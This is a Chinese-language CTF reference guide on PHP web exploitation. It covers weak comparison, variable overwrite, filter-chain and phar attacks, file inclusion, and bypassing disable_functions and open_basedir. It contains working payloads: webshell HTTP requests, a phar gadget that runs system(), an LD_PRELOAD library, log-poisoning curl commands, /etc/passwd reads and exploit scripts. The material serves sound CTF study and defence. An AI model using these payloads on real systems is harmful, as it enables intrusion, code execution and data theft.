---
title: "CTF Web - PHP 特性与绕过技巧"
categories:
  - web
topics:
  - "PHP type juggling"
  - "variable overwrite"
  - "PHP filter chain"
  - "phar deserialization"
  - "disable_functions"
  - "open_basedir"
  - "session"
signals:
  - "preg_replace"
  - "extract("
  - "php://filter"
  - "phar://"
  - "assert("
  - "disable_functions"
  - "allow_url_include"
load_when: "题目是 PHP 源码审计、涉及弱比较/变量覆盖/文件包含/disable_functions 限制时。"
---
# CTF Web — PHP 特性与绕过技巧

> **适用版本**: PHP 5.6–8.3, Apache mod_php / PHP-FPM, phar 扩展, iconv 扩展, session 扩展
> **最后更新**: 2026-11-28
> **覆盖**: 弱类型与比较绕过, 变量覆盖, /e 与代码注入, PHP filter chain, phar, 协议利用, disable_functions 与 open_basedir, session 文件
> **参考**: PHP 手册, OWASP WSTG, Synacktiv, NVD

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [弱类型与比较绕过](#弱类型与比较绕过)
  - [变量覆盖与函数调用](#变量覆盖与函数调用)
  - [正则执行与代码注入](#正则执行与代码注入)
  - [PHP filter chain](#php-filter-chain)
  - [phar 反序列化](#phar-反序列化)
  - [文件包含与协议](#文件包含与协议)
  - [disable_functions 与 open_basedir](#disable_functions-与-open_basedir)
  - [session 文件与上传进度](#session-文件与上传进度)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：源码审计与危险函数定位](#step-1源码审计与危险函数定位)
  - [Step 2：判定 PHP 版本与配置](#step-2判定-php-版本与配置)
  - [Step 3：从弱类型到认证绕过](#step-3从弱类型到认证绕过)
  - [Step 4：构造文件读取与包含](#step-4构造文件读取与包含)
  - [Step 5：突破 disable_functions](#step-5突破-disable_functions)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

PHP 题的三条主线：**弱类型绕过认证**、**文件包含到 RCE**、**受限环境下的提权**。拿到题目先看入口：给了源码就审计危险函数，只给黑盒就先探 `?source=`、`?file=`、`phpinfo` 泄露。

危险函数清单（出现即标记）：

| 函数 | 风险点 |
|------|--------|
| `extract()` / `parse_str()` | 变量覆盖，改写 `$is_admin`、`$flag` |
| `preg_replace()` 带 `/e` | PHP < 7 的代码执行 |
| `create_function()` / `assert()` | 字符串当代码，PHP 8 已移除 |
| `unserialize()` / `phar://` | 反序列化与元数据触发 |
| `include` / `require` / `readfile` | LFI、协议封装、filter chain |
| `call_user_func` / `array_map` | 回调可控即 RCE |
| `file_put_contents` / `move_uploaded_file` | 写 webshell |
| `session_start()` + `upload_progress` | 会话文件内容可控 |

同时收集配置：`phpinfo()`、`php -i`、`?phpinfo=1`、`X-Powered-By`、报错页里的 `disable_functions`、`open_basedir`、`allow_url_include`、`session.save_path`。这些决定了后面能走哪条链。

---

## 核心知识点

### 弱类型与比较绕过

PHP 的 `==` 在类型不同时会做隐式转换，`===` 才比较类型。CTF 里 90% 的绕过围绕这张表：

| 表达式 | PHP 7 | PHP 8 | 说明 |
|--------|-------|-------|------|
| `"0e123" == "0e456"` | true | true | 都当科学计数法的 0 |
| `"abc" == 0` | true | false | PHP 8 改为字符串比较 |
| `"1" == "01"` | true | true | 都是数字字符串 |
| `"" == null` | true | true | |
| `"0" == false` | true | true | |
| `[] == false` | true | true | 空数组转 false |
| `"1e2" == 100` | true | true | 数字字符串 |

利用方式一：magic hash。两个不同字符串的 `md5` 都以 `0e` 开头、后面全数字时，`md5($a) == md5($b)` 成立。

```php
md5("240610708")  = 0e462097431906509019562988736854
md5("QNKCDZO")    = 0e830400451993494058024219903391
md5("aabg7XSs")   = 0e087386482136013740957780965295
sha1("aaroZmOk")  = 0e66507019969427134894567494305185566735
```

利用方式二：数组绕过。`strcmp($input, $flag) == 0` 在 `$input` 是数组时返回 `NULL`，`NULL == 0` 为 true：

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

password[]=x
```

同理 `md5($_POST['a']) == md5($_POST['b'])` 两边都传数组时得到 `null == null`。`in_array($x, [0])` 在 PHP 7 下 `"abc"` 也命中。

利用方式三：科学计数法与进制。`intval("1e2")` 得 100；`"0x1A"` 在 `is_numeric` 里为 false（PHP 7+），但 `intval("0x1A", 0)` 得 26。

```php
if ($_GET['id'] == "1") { ... }   // ?id=1e0、?id=01、?id= 1 都能进
```

### 变量覆盖与函数调用

`extract()` 把数组键变成变量，`parse_str()` 把查询串变成数组，两者都能覆盖已有变量：

```php
extract($_GET);                 // ?is_admin=1
parse_str($_SERVER['QUERY_STRING'], $vars);   // $vars 可控
foreach ($_GET as $k => $v) { $$k = $v; }     // 变量变量
```

覆盖的目标通常是「先赋值、后判断」的写法：

```php
$is_admin = false;
extract($_GET);          // 攻击点：?is_admin=1
if ($is_admin) { echo $flag; }
```

`$$` 与 `$GLOBALS` 组合要注意：`extract()` 不会覆盖 `$GLOBALS` 之外的超全局，但能覆盖函数内的局部变量。若目标是函数内变量，找 `extract()` 在函数体内的调用。

回调注入：

```php
call_user_func($_GET['f'], $_GET['a']);   // ?f=system&a=id
array_map($_GET['f'], $arr);              // ?f=assert
usort($arr, $_GET['cmp']);                // 需两个参数的函数
```

### 正则执行与代码注入

`preg_replace` 的 `/e` 修饰符在 PHP 7 被移除，但老题仍会出现：

```php
preg_replace('/.*/e', 'system("id")', '');        // PHP < 7
preg_replace('/x/e', $_GET['c'], 'x');            // 输入即代码
```

替代入口：`create_function()`（PHP 8 移除）、`assert()` 字符串（PHP 8 移除）、`mb_ereg_replace()` 的 `e` 选项（PHP 7.1 移除）。

```php
assert($_GET['code']);          // PHP < 8：assert("system('id')")
create_function('', $_GET['c']); // PHP < 8
```

现代 PHP 里更常见的是「模板/正则/回调」组合：`preg_match` 本身不执行代码，但如果后面跟着 `eval`、`include` 或 `call_user_func`，正则只是过滤层。

### PHP filter chain

`php://filter` 最初用于读源码（`convert.base64-encode` 防止 PHP 标签被解析），Synacktiv 的研究把它升级成「无文件 RCE」：用一串 `convert.iconv.*` 过滤器把无害的初始字节转换成任意 payload。

原理要点：

1. `convert.base64-decode` 会忽略非法字符，但遇到 `=` 会提前结束，所以要先用 UTF-7 等过滤器把 `=` 消掉。
2. `convert.iconv.ISO2022KR.UTF-8` 会在流前加 `\x1b$)C`，`convert.iconv.UTF16.UTF-8` 加 `\xff\xfe`，这些前置字节用来构造 payload 的开头。
3. 多个 iconv 串联可以把字符集当「拼图」，逐段拼出 `<?php ... ?>`。

生成命令：

```bash
# 安装生成器
git clone https://github.com/synacktiv/php_filter_chain_generator
cd php_filter_chain_generator

# 生成 payload（约 14KB）
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]);?>'
```

产物形如：

```
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|...|resource=php://temp
```

使用条件与坑：

| 条件 | 说明 |
|------|------|
| 存在 `include`/`require` 且参数可控 | 典型 `include($_GET['file'])` |
| 能传长 URL | 14KB 超过 Apache 默认 8KB header 限制，Apache 下要放 POST body，Nginx 默认 16KB 也要注意 |
| `resource=php://temp` | 不需要真实文件，链在内存里生成 |
| iconv 扩展存在 | 缺 `iconv` 直接失败 |

### phar 反序列化

`phar://` 在访问文件时会读取 phar 元数据并反序列化，触发点在 `file_exists`、`filesize`、`getimagesize`、`file_get_contents`、`unlink` 等文件函数上：

```php
file_exists($_GET['file']);   // ?file=phar://upload/evil.jpg
```

生成 phar 需要 `phar.readonly=0`：

```php
<?php
class Evil {
    public $cmd = "id";
    public function __destruct() { system($this->cmd); }
}
@unlink("evil.phar");
$p = new Phar("evil.phar");
$p->startBuffering();
$p->setStub("<?php __HALT_COMPILER(); ?>");
$p["x"] = "y";
$p->setMetadata(new Evil());
$p->stopBuffering();
```

生成的 phar 可以改后缀为 `.jpg` 绕过上传检测，`phar://upload/evil.jpg` 仍能解析。若 `phar://` 被拦，用 `compress.zlib://phar://` 或 `php://filter/resource=phar://...` 包裹。

### 文件包含与协议

| 协议 | 条件 | 用途 |
|------|------|------|
| `php://filter` | 无 | 读源码、filter chain |
| `php://input` | `allow_url_include=On` | POST body 当 PHP 执行 |
| `data://` | `allow_url_include=On` | `data://text/plain;base64,PD9waHA...` |
| `expect://` | expect 扩展 | 直接命令执行 |
| `zip://` | zip 扩展 | 包含压缩包内文件 |
| `compress.zlib://` | zlib | 解压后包含 |
| `file://` | 无 | 本地文件 |
| `glob://` | 无 | 目录枚举（不回显内容） |
| `phar://` | phar 扩展 | 元数据反序列化 |

读源码的标准写法：

```
?file=php://filter/convert.base64-encode/resource=index.php
```

多次编码绕过过滤：

```
php://filter/convert.base64-encode|convert.base64-encode/resource=flag.php
```

### disable_functions 与 open_basedir

`disable_functions` 只禁用函数名，不禁用「能调用系统调用的其他路径」。常见绕过：

| 方法 | 条件 | 说明 |
|------|------|------|
| LD_PRELOAD | `putenv` 可用 + 有 MTA 或可触发新进程 | 劫持 `mail()` 调用的 sendmail |
| FastCGI | 能连 FPM 9000 + 能写文件 | `auto_prepend_file` 指向 payload |
| `.user.ini` | 可写 web 目录 + PHP-CGI/FPM | `auto_prepend_file=shell.jpg` |
| Apache `.htaccess` | `AllowOverride` 开启 | `php_value auto_prepend_file` |
| 会话文件 + LFI | `session.upload_progress` 开启 | 包含 `/tmp/sess_xxx` |
| 内核漏洞/SUID | 有本地命令执行 | 提权阶段 |

LD_PRELOAD 的最小利用：

```c
// evil.c
#include <stdlib.h>
__attribute__((constructor)) void init() {
    system("cat /flag > /tmp/out");
}
```

```bash
gcc -shared -fPIC evil.c -o evil.so
```

```php
putenv("LD_PRELOAD=/tmp/evil.so");
mail("a@b.c", "", "");       // 触发新进程加载 .so
```

`open_basedir` 限制的是路径前缀，常见绕过：

- `glob://` 只能列目录，不能读内容，但能确认文件名。
- `symlink()` + 竞态：先创建指向 `/` 的软链再 `realpath`，部分版本存在 TOCTOU。
- FastCGI 打 `PHP_ADMIN_VALUE open_basedir=/` 直接改配置。
- `chdir()` 到允许目录后再用相对路径，只对部分历史版本有效。

### session 文件与上传进度

`session.save_path` 默认 `/tmp`，文件名 `sess_<PHPSESSID>`。`session.upload_progress.enabled=On` 时，上传请求会把进度写进 session 文件，其中 `name` 字段可控：

```http
POST /upload.php HTTP/1.1
Host: t
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"

<?php system($_GET['c']); ?>
--X
Content-Disposition: form-data; name="file"; filename="a.txt"

x
--X--
```

配合 `Cookie: PHPSESSID=abc`，文件落在 `/tmp/sess_abc`，再 LFI 包含即可执行。注意 `session.serialize_handler` 为 `php` 时内容被序列化包裹，`php_serialize` 时以 `|` 分隔，构造时要对应。

---

## 攻击链与解题流程

### Step 1：源码审计与危险函数定位

```bash
# 拿源码
curl -s "http://t/?file=php://filter/convert.base64-encode/resource=index.php" | base64 -d
# 批量找 sink
grep -nE "extract|parse_str|unserialize|include|preg_replace|assert|call_user_func" src/*.php
```

审计顺序：入口参数 → 过滤函数 → 危险 sink → 是否有 `===`/白名单。先找「过滤最弱的那条路」，不要一上来就硬刚 `preg_match`。

### Step 2：判定 PHP 版本与配置

```bash
curl -s "http://t/phpinfo.php" | grep -E "PHP Version|disable_functions|open_basedir|allow_url_include|session.save_path"
```

没有 phpinfo 就靠行为推断：`assert("1")` 报错说明 PHP 8；`preg_replace` 带 `/e` 报错说明 PHP 7；`str_contains` 可用说明 PHP 8+。

### Step 3：从弱类型到认证绕过

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

user=admin&password=240610708
```

若后端是 `md5($p) == $stored`，而 `$stored` 恰好是 `0e...` 形式，即可绕过。数组绕过则传 `password[]=x`。判定方式：先看注册接口是否返回 hash，或题目是否直接给出 `0e` 开头的值。

### Step 4：构造文件读取与包含

```bash
# 读源码
curl "http://t/?file=php://filter/convert.base64-encode/resource=flag.php"
# 读 flag（无 PHP 标签时直接读）
curl "http://t/?file=/flag"
# 包含日志
curl "http://t/?file=/var/log/apache2/access.log" -H "User-Agent: <?php system('id');?>"
```

日志包含要求：日志路径可读、`User-Agent` 被完整记录、包含时 PHP 标签不被转义。

### Step 5：突破 disable_functions

先确认限制范围：

```php
var_dump(ini_get('disable_functions'));
var_dump(function_exists('putenv'), function_exists('mail'), function_exists('proc_open'));
```

按可用函数选路径：`putenv`+`mail` 走 LD_PRELOAD；能写文件走 `.user.ini`；能连 9000 走 FastCGI；都没有就走 session + LFI。

---

## 常见变体与绕过

### 过滤绕过速查

| 过滤 | 绕过 |
|------|------|
| `preg_match('/php/i', $file)` | 大小写 `PHP://`、`pHp://`、双写 `pphphp://` |
| 拦 `../` | `....//`、`..%2f`、`%2e%2e%2f`、`..%252f` |
| 拦 `flag` | `/fla?`、`/f*`、`glob://` 枚举后读 |
| 拦 `<?php` | `<?=`、`<script language="php">`（老版本） |
| `strpos` 必须以某前缀开头 | `php://filter/.../resource=` 仍在开头时拼接 |
| 只允许字母数字 | filter chain 生成纯过滤串，payload 在资源里 |

### 版本相关

- `preg_replace /e`、`create_function`、`assert(string)`、`each()` 在 PHP 8 全部移除，老 payload 直接报错。
- PHP 8 的 `==` 对非数字字符串改为字符串比较，`"abc" == 0` 不再成立，弱类型题要先确认版本。
- PHP 7.4+ 的 `mb_strtolower` 与编码相关，宽字节注入在 `GBK` 连接下仍有空间（`%df'`）。
- PHP-CGI 参数注入（CVE-2024-4577）影响 Windows 下的 PHP 8.1.x < 8.1.29、8.2.x < 8.2.20、8.3.x < 8.3.8，利用点是 `%AD` 被当作 `-` 传给 php-cgi，可注入 `-d auto_prepend_file=php://input`。

---

## 工具与脚本模板

| 工具 | 用途 | 地址 |
|------|------|------|
| php_filter_chain_generator | 生成 filter chain payload | github.com/synacktiv/php_filter_chain_generator |
| phpggc | PHP 框架 POP 链 | github.com/ambionics/phpggc |
| Gopherus | 生成 gopher 打 Redis/MySQL/FastCGI | github.com/tarunkant/Gopherus |
| chankro | LD_PRELOAD 无 mail 方案 | github.com/TarlogicSecurity/chankro |
| fenjing | Jinja2/SSTI（PHP 题不适用，列此备查） | github.com/Marven11/Fenjing |

### 弱类型探测脚本

```python
import requests, hashlib

URL = "http://t/login"
MAGIC = ["240610708", "QNKCDZO", "aabg7XSs", "aaroZmOk"]

for m in MAGIC:
    r = requests.post(URL, data={"user": "admin", "password": m}, timeout=10)
    print(m, hashlib.md5(m.encode()).hexdigest(), r.status_code, len(r.text))

# 数组绕过
r = requests.post(URL, data={"user": "admin", "password[]": "x"}, timeout=10)
print("array bypass:", r.status_code, "flag" in r.text)
```

### 文件读取批量化

```python
import requests, base64, sys

def read(path):
    r = requests.get("http://t/", params={
        "file": f"php://filter/convert.base64-encode/resource={path}"
    }, timeout=10)
    try:
        return base64.b64decode(r.text.strip()).decode("utf-8", "ignore")
    except Exception:
        return r.text

for p in ["index.php", "flag.php", "/flag", "/etc/passwd"]:
    print("=====", p); print(read(p)[:800])
```

---

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| base64 解码乱码 | 响应里混了 HTML 或其他输出 | 只取纯 base64 段，或换 `convert.base64-encode` 两次 |
| `php://filter` 空白 | 文件不存在或 `include` 前有 `exit` | 换路径，或先 `file_exists` 探测 |
| filter chain 报 iconv 错 | 缺 iconv 或链字符集拼错 | 用官方生成器重新生成，别手改 |
| `phar://` 不触发 | 只做了字符串操作，没走到文件函数 | 找 `file_exists`/`getimagesize` 等真实文件调用 |
| LD_PRELOAD 无效 | 没有触发新进程，或 `putenv` 被禁 | 换 `mail()`/`error_log`/`imap_open` 触发点 |
| session 包含无输出 | 序列化包裹导致 payload 位置不对 | 对应 `session.serialize_handler` 调整 |
| `allow_url_include` 关闭 | `php://input`、`data://` 失效 | 改本地文件包含或 filter chain |
| 传参被 WAF 拦 | 关键字匹配 | 大小写、注释、`%00` 截断（PHP < 5.3.4） |

验证顺序：先确认「文件能读」（`/etc/passwd` 或源码）→ 再确认「代码能执行」（`<?php phpinfo();`）→ 最后取 flag。每一步保留原始响应，区分「路径错」与「执行失败」。

---

## 进阶方向

- Filter chain 与 phar 组合：先用 chain 生成 phar 字节流，再让 `phar://` 触发反序列化，绕过上传限制。
- FastCGI 全链：Gopherus 生成 gopher payload → SSRF 打 9000 → `auto_prepend_file` 指向临时文件。
- `.user.ini` 与 `.htaccess`：写配置比写 webshell 更隐蔽，注意 `user_ini.filename` 与缓存时间（默认 300 秒）。
- 无文件落地：`php://temp` + filter chain + `include`，全程不碰磁盘。
- 与 SQL 注入组合：`INTO OUTFILE` 写 PHP 文件，再用文件包含执行。

---

## 参考来源

- [PHP Manual — Type comparisons](https://www.php.net/manual/en/types.comparisons.php) — 访问于 2026-11-28
- [PHP Manual — Supported protocols and wrappers](https://www.php.net/manual/en/wrappers.php) — 访问于 2026-11-28
- [PHP Manual — session.upload_progress](https://www.php.net/manual/en/session.upload-progress.php) — 访问于 2026-11-28
- [PHP Manual — disable_functions](https://www.php.net/manual/en/ini.core.php#ini.disable-functions) — 访问于 2026-11-28
- [OWASP WSTG — Directory Traversal and File Include](https://wstg.owasp.org/latest/09-Authorization/01-Directory_Traversal_File_Include/) — 访问于 2026-11-28
- [Synacktiv — PHP filters chain: What is it and how to use it](https://www.synacktiv.com/en/publications/php-filters-chain-what-is-it-and-how-to-use-it) — 访问于 2026-11-28
- [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) — 访问于 2026-11-28
- [Gopherus](https://github.com/tarunkant/Gopherus) — 访问于 2026-11-28
- [NVD — CVE-2024-4577](https://nvd.nist.gov/vuln/detail/CVE-2024-4577) — 访问于 2026-11-28
